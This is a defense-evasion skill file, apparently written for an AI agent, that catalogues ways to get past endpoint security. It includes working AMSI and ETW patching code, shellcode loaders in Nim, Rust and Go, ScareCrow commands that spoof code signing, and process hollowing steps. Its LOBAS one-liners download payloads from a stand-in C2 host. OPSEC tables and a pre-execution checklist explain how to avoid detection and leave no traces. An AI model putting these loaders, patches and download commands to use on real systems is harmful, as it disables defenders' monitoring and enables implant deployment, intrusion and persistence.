---
name: defense-evasion
description: "Endpoint defense bypass — AMSI/ETW patching, ScareCrow framework, custom loaders, direct/indirect syscalls, LOLBAS execution, process injection."
allowed-tools: Bash Read Write
metadata:
  subdomain: defense-evasion
  when_to_use: "AMSI bypass, ETW patch, EDR evasion, ScareCrow, custom loader, syscall, LOLBAS, process injection, defense evasion, AV bypass"
  tags: amsi, etw, edr, scarecrow, loader, syscall, lolbas, injection, evasion
  mitre_attack: T1562, T1027, T1055, T1218, T1036, T1140
---

# Defense Evasion Knowledge Base

Defense evasion techniques disable, bypass, or avoid endpoint security controls (AV, EDR, AMSI, ETW) to ensure payloads execute and implants persist without detection. Every technique here has a shelf life — detections evolve constantly. Always test against the target's specific stack before deployment.

## Quick Reference

| Task | Technique | Risk Level |
|------|-----------|------------|
| Disable AMSI | Memory patch `AmsiScanBuffer` | Medium |
| Disable AMSI (stealthier) | Hardware breakpoint on `AmsiScanBuffer` | Low |
| Disable ETW | Patch `EtwEventWrite` | Medium |
| Unhook EDR DLLs | ScareCrow / manual ntdll reload | High |
| Generate evasive payload | ScareCrow with AES encryption | Medium |
| Execute via LOLBAS | mshta, certutil, rundll32, regsvr32 | Varies |
| Process injection | Process hollowing, early bird | High |
| Custom loader | Nim/Rust/Go shellcode runner | Low-Medium |

## MITRE ATT&CK Mapping

| Technique ID | Name | Evasion Relevance |
|-------------|------|-------------------|
| T1562 | Impair Defenses | AMSI/ETW patching, disabling logging |
| T1027 | Obfuscated Files or Information | AES-encrypted shellcode, encoding |
| T1055 | Process Injection | Hollowing, APC injection, thread hijack |
| T1218 | System Binary Proxy Execution | LOLBAS (mshta, rundll32, regsvr32) |
| T1036 | Masquerading | Spoofed code signing, renamed binaries |
| T1140 | Deobfuscate/Decode Files | Runtime decryption of payloads |

## 1. AMSI Bypass Techniques

### Memory Patching (AmsiScanBuffer)
```powershell
# Patch AmsiScanBuffer to return AMSI_RESULT_CLEAN
$patch = [Byte[]](0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3)
$amsi = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
$field = $amsi.GetField('amsiContext', 'NonPublic,Static')
$ptr = [System.Runtime.InteropServices.Marshal]::ReadIntPtr($field.GetValue($null))
$addr = [Win32]::GetProcAddress([Win32]::LoadLibrary("amsi.dll"), "AmsiScanBuffer")
[Win32]::VirtualProtect($addr, [uint32]$patch.Length, 0x40, [ref]0)
[System.Runtime.InteropServices.Marshal]::Copy($patch, 0, $addr, $patch.Length)
```

### Hardware Breakpoint Method (Stealthier)
```
1. Register Vectored Exception Handler (VEH)
2. Set DR0 = address of AmsiScanBuffer
3. Set DR7 to enable breakpoint on execution
4. On exception: set RAX = AMSI_RESULT_CLEAN, advance RIP past function
5. Continue execution

Advantage: No memory patches detectable by EDR memory scanning
Disadvantage: DR registers are per-thread, must set for each thread
```

### Reflection Method
```powershell
[Ref].Assembly.GetType(
    'System.Management.Automation.AmsiUtils'
).GetField(
    'amsiInitFailed',
    'NonPublic,Static'
).SetValue($null, $true)
```

### AMSI Bypass OPSEC Notes
| Method | Detectable By | OPSEC Rating |
|--------|--------------|--------------|
| Memory patch | EDR memory scanning, Integrity checks | Medium |
| Hardware breakpoint | Thread context inspection (rare) | High |
| Reflection (amsiInitFailed) | Script block logging, known signature | Low |
| Forcing AMSI error | Process monitor, event correlation | Medium |

## 2. ETW Patching

### Patching EtwEventWrite
```csharp
IntPtr etwAddr = GetProcAddress(
    GetModuleHandle("ntdll.dll"),
    "EtwEventWrite"
);
uint oldProtect;
VirtualProtect(etwAddr, 1, 0x40, out oldProtect);
Marshal.WriteByte(etwAddr, 0xC3);
VirtualProtect(etwAddr, 1, oldProtect, out oldProtect);
```

### What ETW Patching Disables
- .NET assembly load events (used by EDR to detect execute-assembly)
- PowerShell ScriptBlock logging
- Process creation events via ETW providers
- Network connection telemetry from userland

### ETW OPSEC Notes
- Patch BEFORE loading any tools or assemblies
- Some EDRs monitor `EtwEventWrite` integrity — pair with unhooking
- Kernel-level ETW (ETW Threat Intelligence provider) is NOT affected by userland patches
- Consider patching `NtTraceEvent` as well for deeper coverage

## 3. ScareCrow Framework

### Basic Payload Generation
```bash
# Generate EDR-evasive loader with AES-encrypted shellcode
ScareCrow -I implants/shellcode.bin \
    -Loader binary \
    -domain microsoft.com \
    -encryptionmode AES \
    -o implants/evasive_payload.exe

# DLL output (for sideloading)
ScareCrow -I implants/shellcode.bin \
    -Loader dll \
    -domain microsoft.com \
    -encryptionmode AES \
    -o implants/evasive_payload.dll

# Control process for injection
ScareCrow -I implants/shellcode.bin \
    -Loader binary \
    -domain microsoft.com \
    -injection "C:\\Windows\\System32\\notepad.exe" \
    -encryptionmode AES \
    -o implants/injected_payload.exe
```

### ScareCrow Features
| Feature | Flag | Description |
|---------|------|-------------|
| EDR unhooking | (default) | Loads clean ntdll.dll from disk, replaces hooked copy |
| AES encryption | `-encryptionmode AES` | Encrypts shellcode, decrypts at runtime |
| Code signing spoof | `-domain microsoft.com` | Spoofs authenticode signature |
| Process injection | `-injection <path>` | Injects into specified sacrificial process |
| DLL loader | `-Loader dll` | Output as DLL for sideloading |
| Sandbox evasion | `-sandbox` | Adds anti-sandbox checks (sleep, mouse, CPU) |

## 4. Custom Loaders

### Nim Shellcode Loader
```nim
# Compile: nim c -d:mingw -d:release --app:gui nim_loader.nim
import winim/lean

const encShellcode: array[N, byte] = [ # <ENCRYPTED_SHELLCODE_BYTES> ]
const key: array[16, byte] = [ # <KEY_BYTES> ]

proc main() =
    var shellcode = newSeq[byte](encShellcode.len)
    for i in 0..<encShellcode.len:
        shellcode[i] = encShellcode[i] xor key[i mod key.len]
    let mem = VirtualAlloc(nil, shellcode.len, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
    copyMem(mem, unsafeAddr shellcode[0], shellcode.len)
    var oldProtect: DWORD
    VirtualProtect(mem, shellcode.len, PAGE_EXECUTE_READ, addr oldProtect)
    WaitForSingleObject(CreateThread(nil, 0, cast[LPTHREAD_START_ROUTINE](mem), nil, 0, nil), INFINITE)
main()
```

### Rust Shellcode Loader
```rust
// Build: cargo build --release --target x86_64-pc-windows-gnu
#![windows_subsystem = "windows"]
use std::ptr;
use windows_sys::Win32::System::Memory::*;
use windows_sys::Win32::System::Threading::*;

const ENC_SC: &[u8] = &[ /* <ENCRYPTED_SHELLCODE_BYTES> */ ];
const KEY: &[u8] = &[ /* <KEY_BYTES> */ ];

fn main() {
    let sc: Vec<u8> = ENC_SC.iter().enumerate().map(|(i, b)| b ^ KEY[i % KEY.len()]).collect();
    unsafe {
        let mem = VirtualAlloc(ptr::null(), sc.len(), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        ptr::copy_nonoverlapping(sc.as_ptr(), mem as *mut u8, sc.len());
        let mut op: u32 = 0;
        VirtualProtect(mem, sc.len(), PAGE_EXECUTE_READ, &mut op);
        WaitForSingleObject(
            CreateThread(ptr::null(), 0, Some(std::mem::transmute(mem)), ptr::null(), 0, ptr::null_mut()),
            0xFFFFFFFF);
    }
}
```

### Go Shellcode Loader
```go
// Build: GOOS=windows GOARCH=amd64 go build -ldflags="-s -w -H windowsgui" go_loader.go
package main
import ("syscall"; "unsafe")

var encSC = []byte{ /* <ENCRYPTED_SHELLCODE_BYTES> */ }
var key = []byte{ /* <KEY_BYTES> */ }

func main() {
    sc := make([]byte, len(encSC))
    for i := range encSC { sc[i] = encSC[i] ^ key[i%len(key)] }
    k32 := syscall.MustLoadDLL("kernel32.dll")
    addr, _, _ := k32.MustFindProc("VirtualAlloc").Call(0, uintptr(len(sc)), 0x3000, 0x40)
    syscall.MustLoadDLL("ntdll.dll").MustFindProc("RtlCopyMemory").Call(addr, uintptr(unsafe.Pointer(&sc[0])), uintptr(len(sc)))
    t, _, _ := k32.MustFindProc("CreateThread").Call(0, 0, addr, 0, 0, 0)
    k32.MustFindProc("WaitForSingleObject").Call(t, 0xFFFFFFFF)
}
```

### Loader OPSEC Comparison
| Language | Binary Size | AV Detection Rate | Notes |
|----------|-------------|-------------------|-------|
| Nim | ~50-100 KB | Low | Small, good Win API bindings |
| Rust | ~150-300 KB | Low | Strong type safety, no runtime |
| Go | ~2-5 MB | Low-Medium | Larger binary, distinct import table |
| C/C++ | ~10-50 KB | Medium | Well-known patterns, heavily signatured |
| C# | ~10-30 KB | High | .NET metadata, AMSI applies |

## 5. Direct & Indirect Syscalls

### Concept
```
Normal API Call Flow (hooked by EDR):
  Code -> kernel32.dll -> ntdll.dll [HOOKED] -> syscall

Direct Syscall Flow (bypasses hooks):
  Code -> syscall instruction (SSN resolved at runtime)

Indirect Syscall Flow (stealthier):
  Code -> jump to 'syscall' instruction inside ntdll.dll
  (Return address points to ntdll.dll, not our code)
```

### SSN Resolution Methods
| Method | Description | OPSEC |
|--------|-------------|-------|
| Halo's Gate | Scan neighboring ntdll exports for unhooked SSNs | Medium |
| Hell's Gate | Parse ntdll in memory to find SSNs | Medium |
| Tartarus' Gate | Handle both hooked and unhooked neighbors | High |
| FreshyCalls | Sort Zw* exports by address to derive SSNs | High |
| SysWhispers3 | Generates syscall stubs with multiple techniques | Medium-High |

### Tools
```bash
# SysWhispers3 — generate syscall stubs
python3 syswhispers.py --preset common -o syscalls/
```

## 6. LOLBAS (Living Off the Land)

### mshta.exe (T1218.005)
```bash
mshta.exe http://<C2_HOST>/payload.hta
mshta.exe vbscript:Execute("CreateObject(""Wscript.Shell"").Run ""powershell -ep bypass -f \\<C2>\share\payload.ps1"", 0:close")
```

### certutil.exe (T1140)
```bash
certutil.exe -urlcache -split -f http://<C2_HOST>/payload.exe C:\Windows\Temp\payload.exe
certutil.exe -decode C:\Windows\Temp\encoded.b64 C:\Windows\Temp\payload.exe
```

### rundll32.exe (T1218.011)
```bash
rundll32.exe payload.dll,EntryPoint
rundll32.exe \\<C2_HOST>\share\payload.dll,Start
```

### regsvr32.exe (T1218.010)
```bash
regsvr32.exe /s /n /u /i:http://<C2_HOST>/payload.sct scrobj.dll
```

### LOLBAS OPSEC Summary
| Binary | Detection Risk | Mitigation |
|--------|---------------|------------|
| mshta.exe | High | Use only if no alternative |
| certutil.exe | Very High | Prefer BITSAdmin or PowerShell |
| rundll32.exe | Medium | Use legitimate-looking DLL paths |
| regsvr32.exe | High | Prefer local execution |

## 7. Process Injection

### Process Hollowing (T1055.012)
```
1. CreateProcessW("svchost.exe", ..., CREATE_SUSPENDED)
2. NtUnmapViewOfSection(hProcess, pImageBase)
3. VirtualAllocEx(hProcess, pImageBase, imageSize, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE)
4. WriteProcessMemory(hProcess, pImageBase, maliciousPE, imageSize)
5. SetThreadContext(hThread, &context)
6. ResumeThread(hThread)
```

### Common Injection Targets
| Process | Risk |
|---------|------|
| svchost.exe | Low (if correct parent) |
| RuntimeBroker.exe | Low |
| dllhost.exe | Low |
| explorer.exe | Medium (single instance) |
| notepad.exe | Medium (must justify spawn) |

### Injection OPSEC
- svchost.exe must have services.exe as parent
- Avoid RWX; use RW for write, then change to RX
- EDRs flag executable memory not backed by a file on disk
- `CreateRemoteThread` is heavily monitored; prefer APC injection
- Call stack must look legitimate; use indirect syscalls

## 8. Detection Signatures to Monitor

| Indicator | Signature | Mitigation |
|-----------|-----------|------------|
| AMSI patch | Integrity check on `AmsiScanBuffer` first bytes | Use hardware breakpoint |
| ETW patch | `EtwEventWrite` starts with `0xC3` (ret) | Patch after EDR init |
| Memory scan (RWX) | VirtualAlloc with PAGE_EXECUTE_READWRITE | Allocate RW, then VirtualProtect to RX |
| Unbacked executable memory | Executable pages not mapped to file | Use module stomping |
| Suspicious parent-child | mshta/certutil spawning cmd/powershell | Match expected process trees |
| Shellcode entropy | High entropy sections in PE or memory | Add low-entropy padding |
| Syscall from non-ntdll | `syscall` instruction outside ntdll range | Use indirect syscalls |
| Thread start address | Entry point in unbacked memory | Use callback-based execution |

## 9. Decision Gate

```
Defenses Bypassed (AV/EDR/AMSI/ETW neutralized)
|
+---> Execution: Run payload/implant, load C2 agent in memory
+---> Persistence: Scheduled tasks, registry Run keys, DLL sideloading, COM hijacking
+---> Credential Access: LSASS dump, SAM extraction, Kerberoasting
+---> C2 Channel: Deploy implant, confirm callback, set jitter/sleep obfuscation
```

### Pre-Execution Checklist
- [ ] AMSI bypassed in target PowerShell/CLR context
- [ ] ETW patched to prevent assembly load telemetry
- [ ] Payload tested against target's AV/EDR stack
- [ ] Custom loader compiled and signed (spoofed cert)
- [ ] Injection target process identified and validated
- [ ] Backup evasion technique prepared
- [ ] OPSEC review: no test artifacts left on target

## 10. Tools & Resources

| Tool | Purpose |
|------|---------|
| ScareCrow | EDR evasion payload generator |
| SysWhispers3 | Syscall stub generator |
| Nimcrypt2 | Nim-based packer/loader |
| Freeze | Payload creation with suspend/inject |
| donut | PE/DLL/VBS/JS to shellcode |
| InlineWhispers | BOF-compatible syscall stubs |
